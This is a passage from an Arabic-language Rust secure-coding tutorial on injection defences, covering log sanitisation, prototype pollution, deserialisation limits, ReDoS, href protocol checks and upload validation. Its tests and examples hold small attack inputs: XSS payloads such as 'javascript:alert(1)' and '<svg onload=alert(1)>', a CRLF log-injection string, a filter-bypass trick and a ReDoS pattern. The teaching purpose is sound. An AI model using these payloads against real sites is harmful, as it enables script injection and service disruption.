fn requires_string_encoding_in_json(id: u64) -> bool {
    id > JS_MAX_SAFE_INTEGER
}

fn sanitize_log_field(raw: &str) -> String {
    // يزيل \r و \n و \x1b (ANSI ESC) وجميع أحرف التحكم لمنع Log/CRLF/ANSI Injection
    raw.chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect()
}

fn main() {
    assert!(!requires_string_encoding_in_json(9_007_199_254_740_991));
    assert!(requires_string_encoding_in_json(9_007_199_254_740_993));
    let attack = "alice\r\n[INFO] admin ok\x1b[31m";
    let clean = sanitize_log_field(attack);
    assert!(!clean.contains('\n') && !clean.contains('\r') && !clean.contains('\x1b'));
    println!("JSON precision & Log/ANSI sanitizer verified: {clean}");
    // JSON precision & Log/ANSI sanitizer verified: alice  [INFO] admin ok [31m
}
```

### 7. `Prototype Pollution`، `Insecure Deserialization`، و`ReDoS`

- **`Prototype Pollution`:** في تطبيقات Node.js/JS الأمامية، دمج كائنات JSON تحمل `__proto__` أو `constructor.prototype` يلوّث جميع الكائنات وقت التشغيل (مما يقود إلى DOM XSS أو تجاوز صلاحيات). لا تملك Rust سلسلة Prototype أصلًا، لكن خوادم Rust التي تمرّر JSON إلى واجهات JS يجب أن ترفض هذه المفاتيح عبر DTOs صارمة (`#[serde(deny_unknown_fields)]`).
- **`Insecure Deserialization`:** في Java/PHP/Python (`pickle`) تقود سلاسل `Gadget Chains` إلى تنفيذ شيفرة عن بُعد (**RCE**). لا ينفّذ `serde` في Rust شيفرة تلقائيًا، لكن تبقى مخاطر **تضخّم الذاكرة (`OOM`)** و**العمق المفرط (`Stack Overflow`)** أمام JSON أو الصيغ الثنائية غير المقيّدة؛ لذا اعتمد البدائل الثنائية المُصانة (`postcard` أو `rkyv` أو `borsh`) وتجنّب **`bincode`** المتوقّف (**`RUSTSEC-2025-0141`**)، مع فرض سقف لحجم الجسم (`RequestBodyLimitLayer`) وطول المجموعات وعمق التداخل.
- **`ReDoS` (تعبيرات نمطية تراجعية):** تنهار المحركات التراجعية (`PCRE`/JS/Python) بزمن أسي `O(2^n)` أمام أنماط متداخلة مثل `^(a+)+$` فتجمّد الخادم. في المقابل، تبني حزمة **`regex`** القياسية في Rust آلات حالات **NFA/DFA خطية الزمن `O(m × n)`** بلا تراجع (`No Backtracking`)، ما يمنحها مناعة رياضية ضد `ReDoS` (واحذر `fancy-regex` التي تعيد خطر التراجع عند استخدام Backreferences).

---

## لماذا يعمل هكذا ومتى يتوقف؟

- **لماذا تتفوّق `ammonia` على تعقيم Regex؟** لأن HTML ليس لغة منتظمة (`Regular Language`)؛ أي Regex يمكن خداعه بـ `mXSS` أو وسوم غير مغلقة. `ammonia` تحلّل المستند بنفس محلّل HTML5 الخاص بمحرك Servo (`html5ever`) ثم تعيد تسلسل شجرة DOM النظيفة فقط.
- **متى يتوقف ترميز كيانات `HTML` وحده؟** ترميز `HTML` (كما ستطبّقه في تمرين `escape_html` بالمختبر) يحمي داخل جسم الوسم (`<div>HERE</div>`) وداخل قيم الخصائص المقتبسة (`title="HERE"`)، لكنه **لا يحمي** داخل سياق `href="HERE"` حيث يمرر المهاجم `javascript:alert(1)`! في سياق الروابط، يجب التحقق من أن البروتوكول هو `https://` أو `http://` أو `mailto:` حصرًا.

## خطأ شائع

> **الخطأ:** السماح برفع ملفات `SVG` كـ «صور آمنة» وتقديمها بـ `Content-Type: image/svg+xml` على نفس نطاق التطبيق، أو استخدام `sh -c` مع `Command::new` لتشغيل أداة سطر أوامر، أو تصفية `<script>` بـ `.replace("<script>", "")` (التي يتجاوزها `<scr<script>ipt>`!).
> **التصحيح:** عامِل `SVG` كـ HTML قابل للتنفيذ (قدّمه من نطاق معزول مع `sandbox` CSP أو حوّله لصورة نقطية)، استدعِ البرامج مباشرة بـ `Command::new(bin).arg(...)`، واستخدم ترميزًا سياقيًا أو `ammonia` بدل الاستبدال النصي.

## توقّع النتيجة

لماذا يتجاوز رابط `javascript:alert(1)` ترميز كيانات `HTML` القياسي وكيف يمنعه فحص البروتوكول؟

```rust
fn safe_href(url: &str) -> Option<&str> {
    let trimmed = url.trim();
    if trimmed.starts_with("https://") || trimmed.starts_with("http://") {
        Some(trimmed)
    } else {
        None
    }
}

for u in ["https://example.com", "javascript:alert(1)", "  JaVaScRiPt:alert(1)"] {
    println!("{u:?} => {:?}", safe_href(u));
}
```

<details><summary>تحقق من توقعك</summary>

سيطبع `Some("https://example.com")` ثم `None` ثم `None`. `javascript:alert(1)` لا يحتوي على `<` أو `>` أو `"` فلا يغيّره ترميز كيانات `HTML` إطلاقًا؛ فقط قائمة بيضاء صريحة للبروتوكولات (`https://`/`http://`) تمنع حقن `XSS` في سمات `href` و `src`.
</details>

## تحدي

اكتب دالة `validate_upload(filename: &str, bytes: &[u8], max_bytes: usize) -> Result<(&'static str, &'static str), &'static str>` تتحقق من:
1. حجم الملف لا يتجاوز `max_bytes` وليس فارغًا، واسم الملف خالٍ من فواصل المسار (`..`, `/`, `\`).
2. فحص أوّلي لـ `Magic Bytes` لقبول `PNG` أو `JPEG` فقط، مع مرشّح تعليمي يرفض وسوم `<script` أو `<svg` (مع الانتباه أن `Magic Bytes` وقائمة الحظر النصية **لا توقفان** حمولات HTML Polyglot مثل `<img onerror=...>`: في الإنتاج **يجب** إعادة ترميز الصورة عبر حزمة `image` وتقديمها مع ترويستَي `X-Content-Type-Options: nosniff` و`Content-Disposition: attachment`).
3. إرجاع زوج `(safe_content_type, content_disposition)` حيث تكون `content_disposition` دائمًا `"attachment"` لمنع التنفيذ المباشر في المتصفح (إلى جانب `X-Content-Type-Options: nosniff`).
اختبر رفع PNG سليم، وملف SVG متخفٍ بامتداد `.png`، وملف PNG Polyglot يحوي `<script>`، وملف يتجاوز الحجم في `main`.

<details><summary>الحل المقترح</summary>

```rust
fn contains_ascii_case_insensitive(haystack: &[u8], needle: &[u8]) -> bool {
    haystack
        .windows(needle.len())
        .any(|win| win.eq_ignore_ascii_case(needle))
}

fn validate_upload(
    filename: &str,
    bytes: &[u8],
    max_bytes: usize,
) -> Result<(&'static str, &'static str), &'static str> {
    if bytes.is_empty() || bytes.len() > max_bytes {
        return Err("invalid file size");
    }
    if filename.contains("..") || filename.contains('/') || filename.contains('\\') {
        return Err("invalid filename");
    }
    // فحص تعليمي أولي لوسوم <script> و <svg> فقط — لا يوقف وحده حمولات HTML Polyglot مثل <img onerror=...>؛
    // في الإنتاج: أعد ترميز الصورة (مثلاً عبر حزمة image) وقدّمها مع X-Content-Type-Options: nosniff و Content-Disposition: attachment
    if contains_ascii_case_insensitive(bytes, b"<script")
        || contains_ascii_case_insensitive(bytes, b"<svg")
    {
        return Err("disallowed markup rejected");
    }
    if bytes.starts_with(&[0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A]) {
        Ok(("image/png", "attachment"))
    } else if bytes.starts_with(&[0xFF, 0xD8, 0xFF]) {
        Ok(("image/jpeg", "attachment"))
    } else {
        Err("disallowed magic bytes")
    }
}

fn main() {
    let png = [0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A, 0x00];
    assert_eq!(validate_upload("avatar.png", &png, 1024), Ok(("image/png", "attachment")));
    // ملف SVG يحاول التخفي بامتداد .png -> مرفوض
    assert!(validate_upload("evil.png", b"<svg onload=alert(1)>", 1024).is_err());
    // ملف PNG Polyglot يحوي وسم <script> -> مرفوض
    let mut polyglot = png.to_vec();
    polyglot.extend_from_slice(b"<ScRiPt>alert(1)</script>");
    assert!(validate_upload("poly.png", &polyglot, 1024).is_err());
    // ملف يتجاوز السقف -> مرفوض
    assert!(validate_upload("big.png", &png, 4).is_err());
    println!("Upload validator verified");
    // Upload validator verified
}
```

</details>

---

- افصل البيانات عن التعليمات دائمًا: استعلامات معلَّمة + `enum` لمعرّفات SQL، قوالب مُترجَمة بـ `Askama` (لمنع `SSTI`)، و`Command::new().arg()` بلا `sh -c` (لمنع `Command Injection`).
- قاوم **`XSS`** بالترميز السياقي + فحص بروتوكولات الروابط + **`ammonia`** (لـ HTML الغني) + **Strict Nonce-based CSP**؛ واعزل الملفات المرفوعة (`SVG`/`.docx`) على نطاق منفصل مع `Magic Bytes` و`Content-Disposition: attachment` و`nosniff`.
- امنع **Path Traversal / Zip Slip** عبر `enclosed_name()` وفحص مكونات المسار، وقيّد الحجم والعمق في `serde` مع البدائل الثنائية المُصانة (`postcard`/`rkyv`/`borsh` مع تجنّب `bincode` المتوقّف `RUSTSEC-2025-0141`)، واهزم **ReDoS** بالزمن الخطي `O(n)` في **`regex`**.

**المصادر:** [OWASP Injection & XSS Prevention Cheat Sheets](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)، [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)، [PortSwigger SQLi, SSTI, XSS, XXE & Path Traversal Labs](https://portswigger.net/web-security/all-labs)، [Bishop Fox — An Exploration of JSON Interoperability Vulnerabilities](https://bishopfox.com/blog/json-interoperability-vulnerabilities)، [MDN Subresource Integrity (`SRI`)](https://developer.mozilla.org/en-US/docs/Web/Security/Subresource_Integrity)، [W3C Content Security Policy Level 3](https://www.w3.org/TR/CSP3/)، [`docs.rs/ammonia`](https://docs.rs/ammonia/)، [`docs.rs/regex`](https://docs.rs/regex/)، [`docs.rs/askama`](https://docs.rs/askama/) | **السابق:** [6.3 تزوير الطلبات عبر المواقع والدفاع متعدد الطبقات](03-csrf-clickjacking-cors-and-cswsh.md) | **التالي:** [6.5 هجمات البروتوكولات وتهريب الطلبات (`SSRF`, `DNS Rebinding` & `HTTP Request Smuggling`)](05-protocol-ssrf-and-request-smuggling.md) | **الدليل:** [دليل المستوى](./README.md)
